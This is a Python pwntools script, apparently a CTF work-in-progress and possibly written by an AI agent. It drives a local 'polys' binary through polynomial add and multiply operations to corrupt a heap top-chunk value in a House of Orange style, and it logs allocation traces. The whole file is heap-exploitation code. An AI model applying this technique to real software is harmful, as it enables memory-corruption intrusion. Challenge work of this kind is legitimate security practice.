#!/usr/bin/env python3
from pathlib import Path
from pwn import context, process

context.log_level = "error"

MOD = 0x88000001
OLD_TOP = 0x1F6C1
TARGET = 0x6C1
TOP_MUL = (TARGET * pow(OLD_TOP, -1, MOD)) % MOD
HERE = Path("/work/solve/attempt-codex-01")
BIN = HERE / "extracted/polys"


def sl(io, x):
    io.sendline(str(x).encode())


def add_poly(io, idx, deg, coeff=1):
    sl(io, 1)
    sl(io, idx)
    sl(io, deg)
    for i in range(deg + 1):
        sl(io, coeff if i == 0 else 0)


def mul(io, a, b):
    sl(io, 2)
    sl(io, a)
    sl(io, b)


def show(io, x):
    sl(io, 4)
    sl(io, x)


io = process(str(BIN), env={"LD_PRELOAD": str(HERE / "malloc_trace.so")})
add_poly(io, 0, 15, 1)
add_poly(io, 2, 16, 1)
for _ in range(14):
    mul(io, 2, 0)
add_poly(io, 1, 0, TOP_MUL)
for idx in range(3, 10):
    add_poly(io, idx, 0, 1)
mul(io, 0, 253)
mul(io, 1, 253)
show(io, "0" * 4096)
io.recv(timeout=0.5)

for idx in range(10, 15):
    add_poly(io, idx, 0, 1)
show(io, 10)
sl(io, 5)
out = io.recvall(timeout=2) or b""
(HERE / "alloc_after_orange.stdout").write_bytes(out)
print(out.decode("latin-1", errors="replace")[-2000:])
